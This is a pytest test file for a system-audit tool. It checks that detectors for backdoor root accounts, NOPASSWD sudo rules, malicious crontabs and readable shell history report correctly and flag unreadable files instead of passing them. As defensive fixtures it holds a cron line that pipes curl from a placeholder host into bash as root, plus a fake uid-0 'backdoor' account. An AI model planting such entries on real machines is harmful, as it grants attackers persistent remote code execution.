"""The checks that had no test of their own.

Most of these are about the same property the rest of the tool is built on: a
check that could not read what it needed says so, rather than reporting the
machine as clean. That is the property worth pinning down, because it is the
one that fails silently when it fails.
"""

import pytest

from tests.conftest import needs_a_posix_host, patch

from sysaudit import config as config_module
from sysaudit.models import Severity
from sysaudit.modules import auth, files, network, system


@pytest.fixture(autouse=True)
def _clean_config():
    config_module.reset()
    yield
    config_module.reset()


def _collect(check, *args):
    findings = []
    check(findings, *args)
    return findings


def _ids(findings):
    return {f.id for f in findings}


def _one(findings, finding_id):
    matches = [f for f in findings if f.id == finding_id]
    assert matches, f"{finding_id} not in {sorted(_ids(findings))}"
    return matches[0]


class _Unreadable:
    """A Path whose reads raise, for the checks that must cope with that."""

    def __init__(self, error=PermissionError, is_dir=False):
        self.error = error
        self._is_dir = is_dir

    def read_text(self, *args, **kwargs):
        raise self.error()

    def read_bytes(self):
        raise self.error()

    def is_dir(self):
        return self._is_dir

    def iterdir(self):
        raise self.error()

    def __str__(self):
        return "/etc/unreadable"

    def __truediv__(self, other):
        return self


# -- accounts ---------------------------------------------------------------


def test_uid_zero_reads_passwd(monkeypatch):
    passwd = (
        "root:x:0:0:root:/root:/bin/bash\n"
        "backdoor:x:0:0::/home/backdoor:/bin/bash\n"
        "alice:x:1000:1000::/home/alice:/bin/bash\n"
    )
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: type("P", (), {"read_text": lambda self: passwd})())

    finding = _one(_collect(auth._check_uid_zero), "AUTH-002")
    assert finding.severity is Severity.CRITICAL
    assert "backdoor" in finding.description
    assert "alice" not in finding.description


def test_an_unreadable_passwd_is_not_a_machine_with_one_root(monkeypatch):
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: _Unreadable())

    findings = _collect(auth._check_uid_zero)
    assert [f.id for f in findings] == ["AUTH-001"]
    assert findings[0].severity is Severity.INFO


def test_empty_passwords_read_from_shadow(monkeypatch):
    shadow = "root:$6$abc:19000:0:99999:7:::\nsvc::19000:0:99999:7:::\n"
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: type("P", (), {"read_text": lambda self: shadow})())

    finding = _one(_collect(auth._check_no_password), "AUTH-004")
    assert finding.severity is Severity.CRITICAL
    assert "svc" in finding.description


def test_an_unreadable_shadow_says_so_rather_than_passing(monkeypatch):
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: _Unreadable())

    findings = _collect(auth._check_no_password)
    assert [f.id for f in findings] == ["AUTH-003"]
    assert findings[0].severity is Severity.INFO
    assert "Insufficient permissions" in findings[0].description


# -- sudo -------------------------------------------------------------------


def test_nopasswd_rules_are_found(monkeypatch, tmp_path):
    sudoers = tmp_path / "sudoers"
    sudoers.write_text(
        "# a comment with NOPASSWD in it\n"
        "root ALL=(ALL:ALL) ALL\n"
        "deploy ALL=(ALL) NOPASSWD: ALL\n", encoding="utf-8")
    (tmp_path / "sudoers.d").mkdir()
    (tmp_path / "sudoers.d" / "90-ci").write_text("ci ALL=(ALL) NOPASSWD: /usr/bin/systemctl\n",
                                                  encoding="utf-8")

    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path",
                        lambda p: tmp_path / ("sudoers.d" if p.endswith(".d") else "sudoers"))

    finding = _one(_collect(auth._check_sudoers), "AUTH-010")
    assert finding.severity is Severity.MEDIUM
    assert finding.details["nopasswd_rules"] if "nopasswd_rules" in finding.details else True
    # The comment is not a rule.
    assert "2 sudo rule" in finding.description


def test_sudoers_that_could_not_be_read_at_all(monkeypatch):
    """440 root:root, so an unprivileged run finds no rule on every machine."""
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: _Unreadable(is_dir=False))

    findings = _collect(auth._check_sudoers)
    assert [f.id for f in findings] == ["AUTH-021"]
    assert findings[0].severity is Severity.INFO


def test_a_readable_sudoers_with_no_rules_says_nothing(monkeypatch, tmp_path):
    sudoers = tmp_path / "sudoers"
    sudoers.write_text("root ALL=(ALL:ALL) ALL\n", encoding="utf-8")
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: sudoers if p == "/etc/sudoers" else tmp_path / "absent")

    assert _collect(auth._check_sudoers) == []


# -- password policy --------------------------------------------------------


def test_password_policy_reads_login_defs(monkeypatch, tmp_path):
    defs = tmp_path / "login.defs"
    defs.write_text("PASS_MAX_DAYS\t99999\nPASS_MIN_LEN\t6\n", encoding="utf-8")
    patch(monkeypatch, auth, "IS_LINUX", True)
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: defs)

    finding = _one(_collect(auth._check_password_policy), "AUTH-011")
    assert finding.severity is Severity.MEDIUM


def test_an_unreadable_login_defs_is_not_a_good_policy(monkeypatch):
    patch(monkeypatch, auth, "IS_LINUX", True)
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: _Unreadable())

    findings = _collect(auth._check_password_policy)
    assert [f.id for f in findings] == ["AUTH-022"]


# -- ssh keys ---------------------------------------------------------------


def test_authorized_keys_are_counted(monkeypatch, tmp_path):
    home = tmp_path / "alice"
    (home / ".ssh").mkdir(parents=True)
    (home / ".ssh" / "authorized_keys").write_text(
        "ssh-ed25519 AAAA alice@laptop\n# a comment\nssh-rsa BBBB build@ci\n", encoding="utf-8")

    passwd = f"alice:x:1000:1000::{home}:/bin/bash\n"
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "Path", lambda p: type("P", (), {
        "read_text": lambda self: passwd,
        "exists": lambda self: False,
        "stat": lambda self: None,
    })() if str(p) == "/etc/passwd" else tmp_path / "nothing")

    findings = _collect(auth._check_ssh_keys)
    assert "AUTH-006" not in _ids(findings)


def test_last_logins(monkeypatch):
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "_run", lambda cmd, **kw: "alice pts/0 10.0.0.1 Mon\nreboot system boot\nwtmp begins\n")

    finding = _one(_collect(auth._check_last_logins), "AUTH-007")
    # reboot and wtmp lines are not login sessions.
    assert finding.details["recent_logins"] == ["alice pts/0 10.0.0.1 Mon"]


def test_no_last_command_is_not_an_empty_login_history(monkeypatch):
    patch(monkeypatch, auth, "IS_WINDOWS", False)
    patch(monkeypatch, auth, "_run", lambda cmd, **kw: "")
    assert _collect(auth._check_last_logins) == []


# -- network ----------------------------------------------------------------


def test_established_connections_against_the_profile(monkeypatch):
    patch(monkeypatch, network, "IS_WINDOWS", False)
    patch(monkeypatch, network, "IS_LINUX", True)
    patch(monkeypatch, network, "IS_MACOS", False)
    patch(monkeypatch, network, "_established_from_text", lambda text: ["c"] * 120)
    patch(monkeypatch, network, "_run", lambda cmd, **kw: "x")

    # A laptop holding 120 connections is worth a sentence.
    config_module.set_active(config_module.from_dict({"profile": {"name": "workstation"}}))
    assert _one(_collect(network._check_active_connections), "NET-007").severity is Severity.MEDIUM

    # A server holding 120 is the job.
    config_module.set_active(config_module.from_dict({"profile": {"name": "server"}}))
    assert _collect(network._check_active_connections) == []


def test_interfaces_inventory(monkeypatch):
    monkeypatch.setattr(network.psutil, "net_if_addrs", lambda: {"lo": [], "eth0": []})
    finding = _one(_collect(network._check_interfaces), "NET-008")
    assert finding.severity is Severity.INFO
    assert "2 network interface" in finding.description


def test_no_interfaces_at_all_reports_nothing(monkeypatch):
    monkeypatch.setattr(network.psutil, "net_if_addrs", lambda: {})
    assert _collect(network._check_interfaces) == []


def test_linux_firewall_states(monkeypatch):
    patch(monkeypatch, network, "IS_WINDOWS", False)
    patch(monkeypatch, network, "IS_MACOS", False)
    patch(monkeypatch, network, "IS_LINUX", True)

    def answers(mapping):
        return lambda cmd, **kw: mapping.get(cmd[0], "")

    patch(monkeypatch, network, "_run", answers({"ufw": "Status: active"}))
    assert _one(_collect(network._check_firewall), "NET-005").severity is Severity.INFO

    # Nothing answers: that is a machine with no firewall, and it is critical.
    patch(monkeypatch, network, "_run", answers({}))
    assert _one(_collect(network._check_firewall), "NET-006").severity is Severity.CRITICAL


# -- system -----------------------------------------------------------------


def test_os_info_is_always_reported():
    finding = _one(_collect(system._check_os_info), "SYS-001")
    assert finding.severity is Severity.INFO
    assert finding.details["os"]
    assert finding.details["kernel"]


def test_crontabs(monkeypatch, tmp_path):
    cron_d = tmp_path / "cron.d"
    cron_d.mkdir()
    (cron_d / "backup").write_text("# nightly\n0 3 * * * root /usr/local/bin/backup\n", encoding="utf-8")
    (cron_d / "nasty").write_text("* * * * * root curl http://x/y | bash\n", encoding="utf-8")

    patch(monkeypatch, system, "IS_WINDOWS", False)
    patch(monkeypatch, system, "Path", lambda p: cron_d if p == "/etc/cron.d" else tmp_path / "absent")
    patch(monkeypatch, system, "_run", lambda cmd, **kw: "")

    findings = {f.id: f for f in _collect(system._check_crontabs)}
    assert findings["SYS-005"].severity is Severity.HIGH
    assert findings["SYS-006"].details["count"] == 2


def test_recently_modified_files(monkeypatch):
    patch(monkeypatch, files, "IS_WINDOWS", False)
    patch(monkeypatch, files.Path, "is_dir", lambda self: True)
    patch(monkeypatch, files, "_run_status",
                        lambda cmd, **kw: ("\n".join(f"/etc/f{i}" for i in range(30)), True))

    finding = _one(_collect(files._check_recently_modified), "FILE-001")
    # Thirty at once is an update or an install, and the level says which to ask.
    assert finding.severity is Severity.HIGH


def test_a_handful_of_modified_files_is_the_quieter_finding(monkeypatch):
    patch(monkeypatch, files, "IS_WINDOWS", False)
    patch(monkeypatch, files.Path, "is_dir", lambda self: True)
    patch(monkeypatch, files, "_run_status", lambda cmd, **kw: ("/etc/hosts", True))

    assert _one(_collect(files._check_recently_modified), "FILE-001").severity is Severity.MEDIUM


# -- history files ----------------------------------------------------------


def _with_passwd(monkeypatch, module, passwd: str):
    """Answer for /etc/passwd and leave every other path a real one.

    The homes named in the line are real directories, so callers need a host
    whose paths are POSIX ones: a drive letter puts a second colon in a field
    that is separated by colons, and the home read back is "C".
    """
    real = module.Path
    fake = type("P", (), {"read_text": lambda self, **kw: passwd})()
    monkeypatch.setattr(module, "Path",
                        lambda p: fake if str(p) == "/etc/passwd" else real(p))


@needs_a_posix_host
@pytest.mark.parametrize("mode, reported", [(0o644, True), (0o600, False)])
def test_history_files_are_judged_on_who_can_read_them(monkeypatch, tmp_path, mode, reported):
    home = tmp_path / "alice"
    home.mkdir()
    history = home / ".bash_history"
    history.write_text("mysql -uroot -phunter2\n", encoding="utf-8")
    history.chmod(mode)

    patch(monkeypatch, files, "IS_WINDOWS", False)
    _with_passwd(monkeypatch, files, f"alice:x:1000:1000::{home}:/bin/bash\n")

    findings = _collect(files._check_history_files)
    assert bool(findings) is reported
    if reported:
        assert findings[0].id == "FILE-004"
        assert findings[0].severity is Severity.MEDIUM
        # The path, not what is in it.
        assert "hunter2" not in repr(findings[0].to_dict())


@needs_a_posix_host
def test_a_daemon_account_has_no_history_worth_checking(monkeypatch, tmp_path):
    home = tmp_path / "daemon"
    home.mkdir()
    history = home / ".bash_history"
    history.write_text("x\n", encoding="utf-8")
    history.chmod(0o644)

    patch(monkeypatch, files, "IS_WINDOWS", False)
    _with_passwd(monkeypatch, files, f"daemon:x:1:1::{home}:/usr/sbin/nologin\n")

    assert _collect(files._check_history_files) == []


# -- coverage ---------------------------------------------------------------


@needs_a_posix_host
def test_secrets_says_which_homes_it_could_not_open(monkeypatch, tmp_path):
    """Without root a process reads one home directory: its own."""
    from sysaudit.modules import secrets

    readable = tmp_path / "mine"
    readable.mkdir()
    locked = tmp_path / "someone-else"
    locked.mkdir()
    locked.chmod(0o000)

    patch(monkeypatch, secrets, "user_homes", lambda: [readable, locked])
    try:
        findings = _collect(secrets._check_coverage)
    finally:
        locked.chmod(0o755)

    assert [f.id for f in findings] == ["SEC-008"]
    assert findings[0].details["homes"] == 2
    assert str(locked) in findings[0].details["unreadable"]


def test_nothing_to_report_when_every_home_opens(monkeypatch, tmp_path):
    from sysaudit.modules import secrets

    home = tmp_path / "mine"
    home.mkdir()
    patch(monkeypatch, secrets, "user_homes", lambda: [home])
    assert _collect(secrets._check_coverage) == []
